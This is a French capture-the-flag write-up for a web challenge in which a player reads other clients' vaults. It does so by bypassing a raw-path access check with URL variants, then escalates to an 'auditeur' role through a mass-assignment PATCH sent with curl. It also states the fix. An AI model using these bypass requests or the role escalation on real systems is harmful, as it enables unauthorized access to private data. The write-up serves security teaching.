# Vault Private, writeup

**Catégorie :** Web
**Points :** 200
**Auteur :** Loufa

## Résumé

L'espace client cache deux défauts. Le contrôle d'accès aux coffres regarde le chemin brut de la requête, et une variante de chemin le contourne. Le profil accepte ensuite n'importe quel champ en écriture : on peut se donner le rôle `auditeur` et ouvrir le coffre de direction.

## Reconnaissance

La page "Accéder à votre coffre-fort" affiche un compte de démonstration (`demo@vaultprivate.ndh` / `Demo-2026`). Après connexion, l'interface appelle deux routes de l'API (visibles dans l'onglet Réseau ou dans `espace.js`) :

```text
GET /api/profil        -> {"id":1042,"nom":"Camille Renard",...,"role":"titulaire"}
GET /api/coffres/1042  -> le coffre du compte
```

## Exploitation

1. Contourner le 403. On change l'identifiant du coffre :

```text
GET /api/coffres/1000   -> 403 "Ce coffre ne vous est pas attribué."
```

Le contrôle ne s'applique qu'au chemin exact `/api/coffres/<nombre>`, alors que le serveur accepte d'autres écritures de la même ressource :

```text
GET /api/coffres/1000.json     -> 200
GET /api/coffres/1000/         -> 200
GET //api/coffres/1000         -> 200
GET /api/coffres/%31000        -> 200
```

On lit le coffre du président. Le document "Mandat d'audit 2026" a une note : les auditeurs consultent le coffre Direction n° 7000.

2. Mass assignment.

```text
GET /api/coffres/7000   -> 403 "Ce coffre est réservé aux auditeurs habilités."
```

Cette fois le rôle est vérifié partout, la variante de chemin ne sert à rien. Mais le profil contient `"role":"titulaire"`. Le formulaire du site n'envoie que le nom, l'e-mail et le téléphone, et le serveur recopie pourtant tous les champs reçus :

```bash
curl -b cookies -X PATCH -H 'Content-Type: application/json' \
     -d '{"role":"auditeur"}' http://cible/api/profil
curl -b cookies http://cible/api/coffres/7000
```

Le document "Code de transmission remis au notaire" contient le drapeau dans son champ `contenu`.

## Le correctif

Contrôler l'accès dans le gestionnaire, sur la ressource déjà normalisée, jamais sur le chemin brut avant le routage. N'accepter en écriture que les champs prévus (`nom`, `email`, `telephone`) et ignorer ou refuser tous les autres, `role` en particulier.

## Drapeau

`NDH{...}` (forme donnée à titre d'exemple seulement, jamais le vrai drapeau d'une instance)

## Outils utilisés

- Un navigateur avec ses outils de développement
- curl
